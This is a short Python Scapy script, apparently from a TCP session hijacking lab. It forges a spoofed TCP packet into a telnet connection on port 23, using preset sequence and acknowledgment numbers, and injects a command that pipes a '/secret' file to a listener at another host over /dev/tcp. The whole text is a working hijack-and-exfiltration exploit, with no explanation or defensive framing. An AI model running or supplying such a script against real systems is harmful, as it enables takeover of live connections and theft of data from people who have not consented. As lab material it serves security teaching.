#!/usr/bin/env python3
from scapy.all import *
ip = IP(src="10.9.0.6", dst="10.9.0.5")
tcp = TCP(sport=34232, dport=23, flags="A", seq=458860779, ack=558572088)
data = "\ncat /secret > /dev/tcp/10.9.0.1/9090\n"
pkt = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
